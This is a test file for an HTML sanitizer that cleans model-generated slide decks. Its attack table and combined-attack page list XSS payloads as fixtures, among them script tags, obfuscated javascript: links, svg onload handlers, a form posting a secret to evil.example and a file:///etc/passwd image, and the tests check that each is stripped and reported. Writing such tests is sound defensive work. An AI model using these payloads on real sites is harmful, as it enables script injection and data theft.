/**
 * /v1/sanitize: the input is model output and treated as hostile. Everything
 * that could run code, load from the network or break the design system must
 * go and be reported; the page count must come through unchanged or the input
 * is refused (422).
 */
import { describe, expect, it } from 'vitest';
import { PAGE_MARKER } from '../src/design/constants.js';
import { sanitizeDocument, type SanitizedDoc } from '../src/document/sanitize.js';
import { ServiceError } from '../src/errors.js';

const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
const JPEG = 'data:image/jpeg;base64,/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/2wBDAQkJCQwLDBgNDRgyIRwhMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjL/wAARCAABAAEDASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/9oADAMBAAIRAxEAPwD3+iiigD//2Q==';

const page = (inner: string, attrs = ''): string => `<section class="page" ${attrs}><div class="page-body">${inner}</div></section>`;
const document = (pages: string[]): string => `<html lang="zh-CN" data-kind="slides" data-theme="navy"><head><title>安全样例</title></head><body>${pages.join('')}</body></html>`;
/** The result without the design-system stylesheet, which is the service's own text. */
const markup = (clean: SanitizedDoc): string => clean.html.replace(/<style[\s\S]*?<\/style>/, '');
const codes = (clean: SanitizedDoc): string[] => clean.removed.map((item) => item.what);

function expectError(html: unknown, status: number, code: string): ServiceError {
  try {
    sanitizeDocument(html);
  } catch (err) {
    expect(err).toBeInstanceOf(ServiceError);
    const failure = err as ServiceError;
    expect(failure.status).toBe(status);
    expect(failure.code).toBe(code);
    return failure;
  }
  throw new Error(`expected ${code}, but the input was accepted`);
}

const ATTACKS: Array<[string, string, string]> = [
  ['inline script', '<script>alert(1)</script>', 'tag:script'],
  ['external script', '<script src="https://evil.example/x.js"></script>', 'tag:script'],
  ['style block in the body', '<style>p{background:url(https://evil.example/x.png)}</style>', 'tag:style'],
  ['iframe', '<iframe src="https://evil.example/"></iframe>', 'tag:iframe'],
  ['object', '<object data="https://evil.example/o"></object>', 'tag:object'],
  ['embed', '<embed src="https://evil.example/e">', 'tag:embed'],
  ['form with a field', '<form action="https://evil.example/steal"><input name="secret" value="x"><button>go</button></form>', 'tag:form'],
  ['stylesheet link', '<link rel="stylesheet" href="https://evil.example/s.css">', 'tag:link'],
  ['base', '<base href="https://evil.example/">', 'tag:base'],
  ['meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.example/">', 'tag:meta'],
  ['svg with a script', '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(1)</script><circle r="9"/></svg>', 'tag:svg'],
  ['math', '<math><maction actiontype="statusline#http://evil.example">x</maction></math>', 'tag:math'],
  ['video', '<video src="https://evil.example/v.mp4"></video>', 'tag:video'],
  ['canvas', '<canvas id="c"></canvas>', 'tag:canvas'],
  ['template', '<template><script>alert(1)</script></template>', 'tag:template'],
  ['onclick', '<h2 onclick="alert(1)">标题</h2>', 'attr:onclick'],
  ['onerror', '<p onerror="alert(1)">文字</p>', 'attr:onerror'],
  ['onmouseover', '<p onmouseover="alert(1)">文字</p>', 'attr:onmouseover'],
  ['onfocus with odd spacing', '<p OnFocus = "alert(1)">文字</p>', 'attr:onfocus'],
  ['inline positioning', '<p style="position:fixed;top:0;left:0;width:100%;height:100%">文字</p>', 'attr:style'],
  ['javascript: link', '<p><a href="javascript:alert(1)">点这里</a></p>', 'url:href'],
  ['mixed-case javascript: link', '<p><a href="JaVaScRiPt:alert(1)">点这里</a></p>', 'url:href'],
  ['tab-obfuscated javascript: link', '<p><a href="jav&#x09;ascript:alert(1)">点这里</a></p>', 'url:href'],
  ['data:text/html link', '<p><a href="data:text/html,%3Cscript%3Ealert(1)%3C/script%3E">点这里</a></p>', 'url:href'],
  ['http image', `<img src="http://127.0.0.1:9/a.png" alt="a">`, 'url:src'],
  ['https image', '<img src="https://evil.example/b.png" alt="b">', 'url:src'],
  ['protocol-relative image', '<img src="//evil.example/c.png" alt="c">', 'url:src'],
  ['file image', '<img src="file:///etc/passwd" alt="d">', 'url:src'],
  ['svg data image', '<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=" alt="e">', 'url:src'],
  ['svg data image, unencoded', '<img src="data:image/svg+xml,<svg onload=alert(1)>">', 'url:src'],
  ['srcset', `<img src="${PNG}" srcset="https://evil.example/x 2x" alt="f">`, 'attr:srcset'],
  ['poster', '<div poster="https://evil.example/p.png">文字</div>', 'attr:poster'],
  ['background attribute', '<div background="https://evil.example/bg.png">文字</div>', 'attr:background'],
  ['unknown class', '<p class="fixed-fullscreen">文字</p>', 'class:fixed-fullscreen'],
];

describe('sanitize: hostile input', () => {
  it.each(ATTACKS)('%s is removed and reported', (_name, fragment, code) => {
    const clean = sanitizeDocument(document([page(`<h2>保留的标题</h2>${fragment}<p>保留的正文</p>`)]));
    expect(codes(clean)).toContain(code);
    expect(clean.pages).toBe(1);
    // The harmless content around it is untouched.
    expect(markup(clean)).toContain('<h2>保留的标题</h2>');
    expect(markup(clean)).toContain('<p>保留的正文</p>');
  });

  it('nothing external or executable survives a page that tries everything at once', () => {
    const attack = [
      '<script>alert(1)</script>',
      '<iframe src="https://evil.example/frame"></iframe>',
      '<object data="https://evil.example/o"></object>',
      '<embed src="https://evil.example/e">',
      '<form action="https://evil.example/steal"><input name="a"></form>',
      '<style>@import url("https://evil.example/s.css"); p{background:url(//evil.example/x.png)}</style>',
      '<div style="background:url(https://evil.example/p.png)" onclick="alert(1)" onmouseenter="alert(2)">底</div>',
      '<a href="javascript:alert(1)">一</a><a href="data:text/html,<script>alert(1)</script>">三</a>',
      '<img src="http://127.0.0.1:9/a.png" onerror="alert(1)"><img src="https://evil.example/b.png" srcset="https://evil.example/c 2x">',
      '<svg><script>alert(1)</script></svg><video src="https://evil.example/v.mp4"></video><canvas></canvas>',
    ].join('');
    const clean = sanitizeDocument(document([page(`<h2>标题</h2>${attack}<p>正文</p>`)]));
    const out = markup(clean);
    expect(out).not.toMatch(/https?:\/\//);
    expect(out).not.toContain('evil.example');
    expect(out).not.toContain('127.0.0.1');
    expect(out).not.toMatch(/javascript:/i);
    expect(out).not.toMatch(/\son[a-z]+\s*=/i);
    for (const tag of ['script', 'style', 'iframe', 'object', 'embed', 'form', 'input', 'svg', 'video', 'canvas', 'link', 'base', 'meta http-equiv']) expect(out).not.toContain(`<${tag}`);
    expect(out).toContain('<p>正文</p>');
    expect(clean.pages).toBe(1);
  });

  it('document-level extras are removed and reported at page 0', () => {
    const html = `<!doctype html><html><head><base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/s.css"><meta http-equiv="refresh" content="0;url=https://evil.example/"><title>标题</title></head><body>${page('<p>一</p>')}</body></html>`;
    const clean = sanitizeDocument(html);
    for (const code of ['tag:base', 'tag:link', 'tag:meta']) {
      expect(clean.removed).toContainEqual({ page: 0, what: code, count: 1 });
    }
    expect(clean.spec.title).toBe('标题');
  });

  it('the only URLs that stay are embedded raster images and in-document anchors', () => {
    const clean = sanitizeDocument(document([page(`<img src="${PNG}" alt="a"><img src="${JPEG}" alt="b"><p><a href="#h-1">锚点</a><a href="https://evil.example">外链</a></p>`)]));
    const out = markup(clean);
    expect(out).toContain(`src="${PNG}"`);
    expect(out).toContain(`src="${JPEG}"`);
    expect(out).toContain('href="#h-1"');
    expect(out).not.toContain('evil.example');
    // The anchor keeps its text even though its link was dropped.
    expect(out).toContain('<a>外链</a>');
  });

  it('keeps the one inline style the design system uses, and no height above 100%', () => {
    const clean = sanitizeDocument(document([page('<div class="bars"><div class="bar"><b>80</b><i style="height:80%"></i><span>甲</span></div><div class="bar"><i style="height:130%"></i><span>乙</span></div><div class="bar"><i style="height:50%;position:absolute"></i><span>丙</span></div><p style="height:80%">文字</p></div>')]));
    const out = markup(clean);
    expect(out).toContain('<i style="height:80%"></i>');
    expect(out).not.toContain('130%');
    expect(out).not.toContain('position:absolute');
    expect(out).not.toMatch(/<p style=/);
    expect(clean.removed.filter((item) => item.what === 'attr:style').reduce((sum, item) => sum + item.count, 0)).toBe(3);
  });
});

describe('sanitize: structure is preserved or the input is refused', () => {
  it('keeps the page count and generates the running header and footer', () => {
    const clean = sanitizeDocument(document([page('<h2>一</h2><p>a</p>', 'data-title="一"'), page('<h2>二</h2><p>b</p>', 'data-title="二"'), page('<h2>三</h2><p>c</p>', 'data-title="三"')]));
    expect(clean.pages).toBe(3);
    expect(clean.spec.pages.map((item) => item.title)).toEqual(['一', '二', '三']);
    const out = markup(clean);
    expect(out.match(/<section class="page"/g)).toHaveLength(3);
    expect(out).toContain('<span class="page-num">2 / 3</span>');
    expect(out).toContain('class="page-head-title"');
  });

  it('a page set that names itself nowhere is named by nothing: the title of its first page is not the name of the document', () => {
    const pages = '<section class="page" data-layout="bullets" data-title="项目背景"><div class="page-body"><h2>项目背景</h2><p>正文</p></div></section><section class="page" data-layout="bullets" data-title="现有痛点"><div class="page-body"><h2>现有痛点</h2><p>正文</p></div></section>';
    const nameless = sanitizeDocument(`<html lang="zh-CN" data-kind="slides"><body>${pages}</body></html>`);
    // "项目背景" above every page is what a deck whose name was lost looked like.
    expect(nameless.spec.title).toBe('');
    expect(markup(nameless)).not.toContain('page-head-title');
    expect(nameless.spec.pages.map((page) => page.title)).toEqual(['项目背景', '现有痛点']);
    // Under the name a caller declares for the whole set, on the html element, every page carries it above its own heading.
    const named = sanitizeDocument(`<html lang="zh-CN" data-kind="slides" data-title="企业AI知识库与智能办公解决方案"><body>${pages}</body></html>`);
    expect(named.spec.title).toBe('企业AI知识库与智能办公解决方案');
    expect(markup(named).match(/class="page-head-title">企业AI知识库与智能办公解决方案</g)).toHaveLength(2);
    expect(named.spec.pages.map((page) => page.title)).toEqual(['项目背景', '现有痛点']);
    // A name the page set carries in its own head still names it; the declared one is read first.
    expect(sanitizeDocument(document([page('<p>一</p>')])).spec.title).toBe('安全样例');
    expect(sanitizeDocument(`<html data-title="请求给出的名字"><head><title>页面的名字</title></head><body>${pages}</body></html>`).spec.title).toBe('请求给出的名字');
  });

  it('sanitising twice changes nothing', () => {
    const once = sanitizeDocument(document([page('<h2>一</h2><ul class="bullets"><li>a<li>b</div>'), page('<h2>二</h2><p>b</p>')]));
    const twice = sanitizeDocument(once.html);
    expect(twice.html).toBe(once.html);
    expect(twice.removed).toEqual([]);
    expect(twice.repaired).toEqual([]);
  });

  it('unbalanced tags in the middle of a document are closed and reported', () => {
    const clean = sanitizeDocument(document([page('<h2>一</h2><ul class="bullets"><li>a<li>b</div>'), page('<h2>二</h2><p>ok</p>'), page('<h2>三</h2><p>ok</p>')]));
    expect(clean.pages).toBe(3);
    expect(clean.repaired).toEqual(expect.arrayContaining([{ page: 1, what: 'closed:li', count: 2 }, { page: 1, what: 'closed:ul', count: 1 }]));
    const first = markup(clean).split('<section class="page"')[1] ?? '';
    expect(first).toContain('<li>a</li><li>b</li></ul>');
    expect(first).toContain('1 / 3');
  });

  it('content left outside every page is dropped and reported', () => {
    const clean = sanitizeDocument(document([`${page('<h2>一</h2>')}<p>页面之外的客套话</p><ul><li>x</li></ul>`]));
    expect(clean.pages).toBe(1);
    expect(clean.removed).toContainEqual({ page: 0, what: 'content-outside-pages', count: 2 });
    expect(markup(clean)).not.toContain('客套话');
  });

  it('angle brackets inside text stay text', () => {
    const clean = sanitizeDocument(document([page('<ul class="bullets"><li>5 < 6 且 7 > 3</li><li>当 a &lt; b 时成立</li></ul>')]));
    const out = markup(clean);
    expect(out).toContain('5 &lt; 6 且 7 &gt; 3');
    expect(out).toContain('当 a &lt; b 时成立');
    expect(out).not.toContain('<6');
  });

  it('a page opened inside another page is refused', () => {
    const failure = expectError(document([page(`<h2>一</h2>${page('<p>内层</p>')}`)]), 422, 'NESTED_PAGES');
    expect(failure.detail).toEqual({ page: 1 });
  });

  it('a middle page that is never closed reads as nesting and is refused', () => {
    expectError(`<html data-kind="slides"><body><section class="page"><h2>一</h2><p>a</p></section><section class="page"><h2>二</h2><p>b</p><section class="page"><h2>三</h2><p>c</p></section></body></html>`, 422, 'NESTED_PAGES');
  });

  it('markup without any page becomes one page', () => {
    const clean = sanitizeDocument('<html><body><p>只有一段话</p></body></html>');
    expect(clean.pages).toBe(1);
    expect(markup(clean)).toContain('<p>只有一段话</p>');
  });

  it('refuses empty and non-string input', () => {
    expectError('', 422, 'EMPTY');
    expectError('   \n ', 422, 'EMPTY');
    expectError(null, 400, 'INVALID_HTML');
    expectError({ html: '<p>x</p>' }, 400, 'INVALID_HTML');
  });
});

describe('sanitize: truncated output is a failure, never a shorter document', () => {
  const whole = `<html data-kind="slides"><body>${page('<h2>一</h2><p>第一页写完了</p>')}`;

  it.each([
    ['cut in the middle of the text of the last page', `${whole}<section class="page"><h2>二</h2><p>输出到这里突然`],
    ['cut right after the last page opens', `${whole}<section class="page"><h2>二</h2>`],
    ['cut inside a tag', `${whole}<section class="page"><h2>二</h2><p class="cap`],
    ['cut inside an attribute value', `${whole}<section class="page"><h2>二</h2><p title="abc`],
    ['cut inside a comment', `${whole}<section class="page"><h2>二</h2><!-- 还没写完`],
    // A script tag that is never closed swallows everything after it, so the page never ends.
    ['cut inside an unterminated script on the last page', `${whole}<section class="page"><h2>二</h2><script>alert(1)`],
    ['cut before the last page closes, in --page-- form', `${page('<h2>一</h2><p>a</p>')}\n${PAGE_MARKER}\n<section class="page"><h2>二</h2><ul class="bullets"><li>a<li>b`],
  ])('%s is refused with 422 TRUNCATED', (_name, html) => {
    const failure = expectError(html, 422, 'TRUNCATED');
    expect(failure.message).toMatch(/whole document again/);
  });

  it('a cut that lands exactly on a page boundary cannot be told from a complete document', () => {
    // The service sees a well-formed document. Callers must not send output that was cut off at the source.
    const clean = sanitizeDocument(`${whole}${page('<h2>二</h2><p>b</p>')}`);
    expect(clean.pages).toBe(2);
  });
});

describe('sanitize: --page-- separated pages', () => {
  it('pages separated by the marker keep their count and the markers are not content', () => {
    const clean = sanitizeDocument([page('<h2>一</h2><p>a</p>'), page('<h2>二</h2><p>b</p>'), page('<h2>三</h2><p>c</p>')].join(`\n${PAGE_MARKER}\n`));
    expect(clean.pages).toBe(3);
    expect(clean.removed).toEqual([]);
  });

  it('bare fragments separated by the marker each become a page', () => {
    const clean = sanitizeDocument(`<h2>一</h2><p>a</p>\n${PAGE_MARKER}\n<h2>二</h2><p>b</p>`);
    expect(clean.pages).toBe(2);
    expect(clean.spec.pages.map((item) => item.title)).toEqual(['一', '二']);
  });

  it('a blank page between markers is dropped and reported', () => {
    const clean = sanitizeDocument(`<h2>一</h2><p>a</p>\n${PAGE_MARKER}\n\n${PAGE_MARKER}\n<h2>三</h2><p>c</p>`);
    expect(clean.pages).toBe(2);
    expect(clean.removed.map((item) => item.what)).toContain('blank-page');
  });

  it('prose between pages is dropped and reported', () => {
    const clean = sanitizeDocument(`好的，以下是您要的幻灯片：\n${PAGE_MARKER}\n${page('<h2>一</h2><p>a</p>')}\n${PAGE_MARKER}\n${page('<h2>二</h2><p>b</p>')}\n${PAGE_MARKER}\n希望对您有帮助！`);
    expect(clean.pages).toBe(2);
    expect(clean.removed.map((item) => item.what)).toContain('content-outside-pages');
    expect(markup(clean)).not.toContain('希望对您有帮助');
  });
});
